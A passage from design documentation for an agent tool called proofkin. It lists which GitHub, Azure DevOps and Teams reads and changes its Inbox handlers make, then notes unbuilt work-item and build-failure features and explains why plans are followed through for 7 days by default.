  proposed for it, and the members you allow for its repository;
- the handlers' reads of who can read a Teams chat or channel (Work IQ) and a repository
  (GitHub or Azure DevOps, with the repository's account);
- the assigned-work handler's reads of the issues and work items a request names, with their
  discussion, and of who the repository's account is there (GitHub's `user`, or Azure Boards'
  `@Me` for a token), through GitHub and Azure DevOps with the repository's account, and again
  before it drafts a plan for one;
- the follows' looks at what they follow, through GitHub and Azure DevOps with the
  repository's account and through Work IQ with your sign-in, and a follow-through's reads of
  its repository's newest pull requests, to find its plan's; the agent's subscription to a
  repository's events on github.com (`gh webhook forward`, with the repository's account,
  shared with plans, Fix main first, the tracker and merge rules: the events' content is never
  kept, see [GitHub events](github-events.md)); and
  the checks of your own conditions, with what a look read, as model calls;
- the changes the handlers make by their policies, signed off or on their own, and undo at
  your ask: through Work IQ with your sign-in, and through GitHub and Azure DevOps with the
  repository's account, each with the AI label, the assigned-work handler's progress reports
  too; and the plans they start, which run on your peers as any plan does;
- the digest, when it goes by mail or Teams;
- the audit records of GitHub's and Azure Boards' calls, and of the handlers' runs and
  changes, when an audit sink is set.

The Inbox is never sent to peers.

## Design notes

What isn't built yet, and why some defaults are what they are.

### What isn't built yet

- **Work items** ([#2193](https://github.com/mcbelton/proofkin/issues/2193), see
  [Work items](#work-items)): checking that a work item is ready and not too big before a plan,
  starting an `auto` plan only once its squad has a free slot, limiting the Inbox's plans in a
  repository (at most so many a day, and so many at once), opening its pull request on the
  repository's own terms (closing or linking the work item, its reviewers, a work
  repository's presentation), moving the work item's state, and replying where you were asked.
  Until then, at `auto` the handler starts a plan for each issue or work item it takes, 3 at
  most a run, bounded only by its daily budget and the members you allow.
- **Questions and build failures** (see
  [Questions and build failures](#questions-and-build-failures)): answering a status question
  that names what it asks about only in words ("the passkey fix") without its number or link,
  the status of pull requests on Azure Repos and of Azure Boards work items for a repository on
  GitHub, releases on Azure Repos, pushing the fix to the pull request's own branch, taking
  build failures from GitHub's notifications of failed runs, and build failures on Azure Repos,
  which the handler leaves out for now.

### Why it follows for 7 days

[#2193](https://github.com/mcbelton/proofkin/issues/2193) describes following a plan through
for 5 days by default: the built-in follows for 7, as long as a plan's own step may run (a
step's `timeout=` is at most 7 days), so that it doesn't give up on a plan still within its own
time bound. Change it with the handler's follow ([Follows](#follows)).